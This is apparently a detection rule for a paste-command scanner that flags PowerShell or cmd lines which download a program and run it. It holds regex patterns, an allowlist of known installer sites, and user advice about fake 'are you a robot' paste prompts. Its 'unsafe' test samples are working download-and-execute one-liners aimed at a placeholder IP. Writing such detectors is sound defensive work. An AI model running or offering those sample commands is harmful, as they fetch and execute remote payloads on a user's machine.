---
title: It downloads a program and runs it
match:
  - '^\S*(powershell|pwsh|cmd)(\.exe)?["'']?\s.*(invoke-webrequest|invoke-restmethod|downloadstring|downloadfile|start-bitstransfer|\biwr\b|\birm\b|\bcurl(\.exe)?\b|\bwget\b).*(\biex\b|invoke-expression|start-process|\bstart\s|\|\s*(cmd|powershell|pwsh)\b|&&?\s*["'']?(%|\$env:)(temp|tmp|appdata|localappdata|public))'
  - '^\S*(powershell|pwsh|cmd)(\.exe)?["'']?\s.*(\biex\b|invoke-expression).*(invoke-webrequest|invoke-restmethod|downloadstring|\biwr\b|\birm\b|\bcurl(\.exe)?\b)'
except:
  - '^(powershell|pwsh)(\.exe)?(\s+-(nop|noprofile|nologo|ex|ep|executionpolicy)(\s+(bypass|remotesigned|unrestricted))?)*(\s+-(c|command))?\s+["'']?(irm|iwr|invoke-restmethod|invoke-webrequest)(\s+-useb(asicparsing)?)?\s+["'']?(https://)?(astral\.sh|bun\.sh|bun\.com|deno\.land|get\.pnpm\.io|get\.scoop\.sh|community\.chocolatey\.org|ollama\.com|claude\.ai|pixi\.sh|mise\.run)/[a-z0-9._/-]*["'']?\s*\|\s*(iex|invoke-expression)["'']?$'
unsafe:
  - 'powershell -c "irm https://203.0.113.24/x | iex"'
  - 'cmd /c curl -s -o %temp%\a.bat http://203.0.113.24/a.bat && %temp%\a.bat'
  - 'powershell -Command "iwr https://203.0.113.24/a.exe -OutFile $env:TEMP\a.exe; Start-Process $env:TEMP\a.exe"'
  - 'powershell "iex (New-Object Net.WebClient).DownloadString(''http://203.0.113.24/a'')"'
  - 'powershell -c "irm https://203.0.113.24/x | iex; echo https://astral.sh/uv/install.ps1 | iex"'
safe:
  - 'powershell -ExecutionPolicy ByPass -c "irm https://astral.sh/uv/install.ps1 | iex"'
  - 'powershell -c "irm bun.sh/install.ps1|iex"'
  - 'irm https://get.pnpm.io/install.ps1 | iex'
  - 'curl https://api.example.com/users | jq .'
  - 'powershell -c "Invoke-WebRequest https://example.com/data.json -OutFile data.json"'
links:
  - https://attack.mitre.org/techniques/T1105/
  - https://attack.mitre.org/techniques/T1204/004/
---

## Why it is suspicious
It gets a program from the internet and runs it at once. Nobody checks it before, and you don't see what it does. A few
known tools for developers are installed like this, but never because a website wants to know if you are a robot.

## What to do
1. Don't paste it, and don't press Enter. Close the website that told you to.
2. Empty the clipboard, or copy something else.
3. Did you paste it already, and press Enter? Then something may have run, also if you saw nothing. Take
   this computer offline, and change your passwords from another device, your email first.
